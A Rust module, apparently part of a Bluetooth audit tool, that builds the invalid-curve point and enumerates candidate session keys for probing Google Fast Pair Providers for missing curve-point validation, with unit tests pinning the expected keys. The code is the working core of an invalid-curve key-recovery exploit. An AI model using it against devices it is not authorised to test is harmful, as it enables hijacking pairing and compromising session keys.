//! Invalid-curve candidate secrets for the Fast Pair Key-Based Pairing probe.
//!
//! WhisperPair point validation (CVE-2018-5383 class, Fast Pair §4.5) is only
//! *conclusive* when the request is encrypted under a key the Provider can
//! actually derive. A probe that corrupts a valid point and encrypts under an
//! unrelated key proves nothing: a Provider that accepts the bad point but
//! derives a different secret answers exactly the same way as one that
//! rejected it.
//!
//! The fix is the KU Leuven reference attack: send a point that is **off**
//! secp256r1 and lies on its quadratic **twist**, where it has a small order.
//! The Provider computes `z = d · Q` with its own secret `d`; in a group of
//! order 5 the result is one of `P, 2P, 3P, 4P` depending on `d mod 5`, so the
//! attacker can enumerate every `K = SHA-256(hex(x))[0..16]` the Provider could
//! produce and send one request per candidate. A response to any of them is
//! proof that the point was accepted and no validation is performed.
//!
//! This module is a pure codec — no I/O — so it is unit-testable, and the
//! group arithmetic is done here rather than delegated to a validating point
//! type (the point is deliberately *not* on secp256r1, so a public key that
//! decodes would refuse it).

use anyhow::{Result, anyhow};
use p256::{FieldBytes, FieldElement};
use sha2::{Digest, Sha256};

/// The X-coordinate of the order-5 invalid-curve point, from the WhisperPair
/// reference implementation (KU Leuven COSIC
/// `toolkit-server/src/protocol.ts::generateInvalidSharedSecret`).
pub const INVALID_CURVE_POINT_X: [u8; 32] = [
    0xb7, 0x0b, 0xf0, 0x43, 0xc1, 0x44, 0x93, 0x57, 0x56, 0xf8, 0xf4, 0x57, 0x8c, 0x36, 0x9c, 0xf9,
    0x60, 0xee, 0x51, 0x0a, 0x5a, 0x0f, 0x90, 0xe9, 0x3a, 0x37, 0x3a, 0x21, 0xf0, 0xd1, 0x39, 0x7f,
];

/// The Y-coordinate of the same point.
pub const INVALID_CURVE_POINT_Y: [u8; 32] = [
    0x4a, 0x2e, 0x0d, 0xed, 0x57, 0xa5, 0x15, 0x6b, 0xb8, 0x2e, 0xb4, 0x31, 0x4c, 0x37, 0xfd, 0x41,
    0x55, 0x39, 0x5a, 0x7e, 0x51, 0x98, 0x8a, 0xf2, 0x89, 0xcc, 0xe5, 0x31, 0xb9, 0xc1, 0x71, 0x92,
];

/// The raw `X || Y` form (64 bytes, no SEC1 prefix) of the point — exactly
/// what a Key-Based Pairing payload's public-key field carries.
pub fn invalid_curve_point_raw64() -> [u8; 64] {
    let mut out = [0u8; 64];
    if let Some((x_dst, y_dst)) = out.split_at_mut_checked(32) {
        x_dst.copy_from_slice(&INVALID_CURVE_POINT_X);
        y_dst.copy_from_slice(&INVALID_CURVE_POINT_Y);
    }
    out
}

/// The uncompressed SEC1 form (`0x04 || X || Y`).
pub fn invalid_curve_point_uncompressed() -> Vec<u8> {
    let mut out = Vec::with_capacity(65);
    out.push(0x04);
    out.extend_from_slice(&INVALID_CURVE_POINT_X);
    out.extend_from_slice(&INVALID_CURVE_POINT_Y);
    out
}

/// A point on a short-Weierstrass curve `y² = x³ + ax + b`. `None` is the point
/// at infinity — modelled with `Option` rather than a sentinel coordinate, so a
/// caller cannot mistake the identity for a real point.
type Affine = Option<(FieldElement, FieldElement)>;

/// The curve parameter `a = -3` for secp256r1 (and, identically, for its
/// quadratic twist). `b` never appears in the double-and-add formulas, so one
/// value serves both curves.
const CURVE_A: [u8; 32] = [
    0xff, 0xff, 0xff, 0xff, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xfc,
];

/// Build a field element from a big-endian representation.
fn field(bytes: &[u8; 32]) -> Result<FieldElement> {
    let repr = FieldBytes::clone_from_slice(bytes);
    FieldElement::from_bytes(&repr)
        .into_option()
        .ok_or_else(|| anyhow!("not a valid secp256r1 field element"))
}

/// `a` for the group law.
///
/// The constant is a static `[u8; 32]`, so a decode failure cannot happen;
/// rather than "unwrap" the guarantee, route it through the same fallible
/// path as every other parse and let a (impossible) failure surface.
fn curve_a() -> Result<FieldElement> {
    field(&CURVE_A)
}

/// Add two affine points with the short-Weierstrass group law.
///
/// The identity (`None`) is a left- and right-identity, so `None + P = P`.
/// Dropping that case made every double-and-add start from the identity and
/// stay there, which silently produced zero candidate secrets.
fn add(p: Affine, q: Affine) -> Result<Affine> {
    let (Some((x1, y1)), Some((x2, y2))) = (p, q) else {
        // Identity + P = P (and identity + identity = identity).
        return Ok(p.or(q));
    };
    if x1 == x2 {
        // Same x-coordinate: a doubling, or a sum landing on the identity.
        if bool::from((y1 + y2).is_zero()) {
            return Ok(None);
        }
        // λ = (3x1² + a) / (2y1)
        let numerator = x1.square() + x1.square() + x1.square() + curve_a()?;
        let lambda = numerator * invert(y1 + y1)?;
        return Ok(third(lambda, x1, y1, x1));
    }
    // λ = (y2 - y1) / (x2 - x1)
    let lambda = (y2 - y1) * invert(x2 - x1)?;
    Ok(third(lambda, x1, y1, x2))
}

/// Complete `(λ² - x1 - x2, λ(x1 - x3) - y1)` — valid for both the doubling
/// (where `x2 = x1`) and the general case.
fn third(lambda: FieldElement, x1: FieldElement, y1: FieldElement, x2: FieldElement) -> Affine {
    let x3 = lambda.square() - x1 - x2;
    let y3 = lambda * (x1 - x3) - y1;
    Some((x3, y3))
}

/// Invert a field element, reporting the zero case (which never happens when
/// doubling a point of order 5) instead of silently producing garbage.
fn invert(fe: FieldElement) -> Result<FieldElement> {
    fe.invert()
        .into_option()
        .ok_or_else(|| anyhow!("field element is zero and has no inverse"))
}

fn parse_point(x: &[u8; 32], y: &[u8; 32]) -> Result<Affine> {
    Ok(Some((field(x)?, field(y)?)))
}

/// Multiply a point by a small scalar with double-and-add.
fn mul(k: u32, p: Affine) -> Result<Affine> {
    let mut acc: Affine = None;
    let mut point = p;
    let mut remaining = k;
    while remaining > 0 {
        if remaining & 1 == 1 {
            acc = add(acc, point)?;
        }
        remaining >>= 1;
        if remaining > 0 {
            point = add(point, point)?;
        }
    }
    Ok(acc)
}

/// Render a field element as the minimal lowercase hex string the reference
/// implementation hashes: `BN.toString("hex")` emits no leading zeros, so a
/// value whose top *nibble* is zero drops it too.
fn minimal_hex(fe: &FieldElement) -> String {
    let full = crate::native::hex::encode(&fe.to_bytes());
    let trimmed = full.trim_start_matches('0');
    if trimmed.is_empty() {
        "0".to_string()
    } else {
        trimmed.to_string()
    }
}

/// `K = SHA-256(hex(x))[0..16]` — the Fast Pair session key the Provider derives
/// from a shared point whose x-coordinate is `x`.
fn candidate_secret(x: &FieldElement) -> [u8; 16] {
    let digest = Sha256::digest(minimal_hex(x).as_bytes());
    let mut out = [0u8; 16];
    if let Some(prefix) = digest.get(..16) {
        out.copy_from_slice(prefix);
    }
    out
}

/// Every distinct session key a Provider with no curve-point validation could
/// derive from [`INVALID_CURVE_POINT_X`] / [`INVALID_CURVE_POINT_Y`].
///
/// Four multiples are enumerated (`1..=4`); `0` and `5` are the identity, from
/// which no key can be derived either. Two of the four share an x-coordinate —
/// in a group of order 5, `3P = -2P` and `4P = -P`, and negation negates only
/// `y` — so the distinct candidate count is two, matching the reference
/// implementation's de-duplicating `Set`.
pub fn invalid_curve_candidate_secrets() -> Result<Vec<[u8; 16]>> {
    let point = parse_point(&INVALID_CURVE_POINT_X, &INVALID_CURVE_POINT_Y)?;
    let mut secrets: Vec<[u8; 16]> = Vec::new();
    for k in 1u32..=4 {
        let Some((x, _)) = mul(k, point)? else {
            continue;
        };
        let secret = candidate_secret(&x);
        if !secrets.contains(&secret) {
            secrets.push(secret);
        }
    }
    Ok(secrets)
}

#[cfg(test)]
mod tests {
    use super::*;

    /// secp256r1's `b`, used by the self-check that proves the rogue point is
    /// not on the curve (and is on the twist).
    const CURVE_B: [u8; 32] = [
        0x5a, 0xc6, 0x35, 0xd8, 0xaa, 0x3a, 0x93, 0xe7, 0xb3, 0xeb, 0xbd, 0x55, 0x76, 0x98, 0x86,
        0xbc, 0x65, 0x1d, 0x06, 0xb0, 0xcc, 0x53, 0xb0, 0xf6, 0x3b, 0xce, 0x3c, 0x3e, 0x27, 0xd2,
        0x60, 0x4b,
    ];

    fn hex_string(bytes: &[u8]) -> String {
        bytes.iter().map(|b| format!("{b:02x}")).collect()
    }

    /// The point is *not* on secp256r1 and *is* on the quadratic twist, which is
    /// what gives it order 5 in the group a non-validating implementation
    /// computes.
    #[test]
    fn the_rogue_point_is_off_curve() {
        let parsed = parse_point(&INVALID_CURVE_POINT_X, &INVALID_CURVE_POINT_Y);
        let opt = parsed.expect("point parses"); // audit-allow: test
        let Some((x, y)) = opt else {
            panic!("the rogue point should not be the identity"); // audit-allow: test
        };
        let b = field(&CURVE_B).expect("b"); // audit-allow: test
        let a = curve_a().expect("a"); // audit-allow: test
        let on_p256 = bool::from((y.square() - (x.square() * x + a * x + b)).is_zero());
        assert!(!on_p256, "the point must not be on secp256r1"); // audit-allow: test

        // The twist is y² = x³ - 3x + b' with b' = b + 4.
        let mut four_bytes = [0u8; 32];
        if let Some(last) = four_bytes.last_mut() {
            *last = 4;
        }
        let four = field(&four_bytes).expect("4"); // audit-allow: test
        let on_twist = bool::from((y.square() - (x.square() * x + a * x + b + four)).is_zero());
        assert!(on_twist, "the point should lie on the quadratic twist"); // audit-allow: test
    }

    /// The point has order 5 on the twist — the property the candidate
    /// enumeration relies on.
    #[test]
    fn the_rogue_point_has_order_five() {
        let point = parse_point(&INVALID_CURVE_POINT_X, &INVALID_CURVE_POINT_Y).expect("point"); // audit-allow: test
        let five = mul(5, point).expect("5 * P"); // audit-allow: test
        assert!(five.is_none(), "5 * P must be the identity"); // audit-allow: test
        let four = mul(4, point).expect("4 * P"); // audit-allow: test
        assert!(four.is_some(), "4 * P must not be the identity"); // audit-allow: test
    }

    /// Two distinct candidates, matching the reference de-duplicating set, with
    /// the values the reference implementation produces.
    #[test]
    fn candidate_secrets_match_the_reference_values() {
        let secrets = invalid_curve_candidate_secrets().expect("secrets"); // audit-allow: test
        assert_eq!(secrets.len(), 2); // audit-allow: test
        let point = parse_point(&INVALID_CURVE_POINT_X, &INVALID_CURVE_POINT_Y).expect("point"); // audit-allow: test
        let x1 = mul(1, point).expect("1*P").expect("not identity").0; // audit-allow: test
        let x2 = mul(2, point).expect("2*P").expect("not identity").0; // audit-allow: test
        let s0 = secrets.first().copied().expect("first secret"); // audit-allow: test
        let s1 = secrets.get(1).copied().expect("second secret"); // audit-allow: test
        assert_eq!(s0, candidate_secret(&x1)); // audit-allow: test
        assert_eq!(s1, candidate_secret(&x2)); // audit-allow: test
        // Pinned against the reference implementation's derivation.
        let first = hex_string(&s0);
        let second = hex_string(&s1);
        assert_eq!(first, "33d5930cb13077aeded3d4f5790956c1"); // audit-allow: test
        assert_eq!(second, "34d72416783c8659c471b40668b911cb"); // audit-allow: test
    }

    /// The minimal-hex rendering must match `BN.toString("hex")`, which drops
    /// leading zero *nibbles* and not just whole zero bytes.
    #[test]
    fn minimal_hex_matches_bn_rendering() {
        // 0x0abc -> "abc" (BN drops the leading zero nibble).
        let mut bytes = [0u8; 32];
        if let Some(tail) = bytes.get_mut(30..32) {
            tail.copy_from_slice(&[0x0a, 0xbc]);
        }
        let fe = field(&bytes).expect("0x0abc"); // audit-allow: test
        assert_eq!(minimal_hex(&fe), "abc"); // audit-allow: test
        // Zero renders as "0" in BN, not "".
        let zero = FieldElement::default();
        assert_eq!(minimal_hex(&zero), "0"); // audit-allow: test
    }

    #[test]
    fn point_uncompressed_is_sec1() {
        let point = invalid_curve_point_uncompressed();
        assert_eq!(point.len(), 65); // audit-allow: test
        assert_eq!(point.first(), Some(&0x04)); // audit-allow: test
        assert_eq!(point.get(1..33), Some(INVALID_CURVE_POINT_X.as_slice())); // audit-allow: test
        assert_eq!(point.get(33..65), Some(INVALID_CURVE_POINT_Y.as_slice())); // audit-allow: test
    }
}
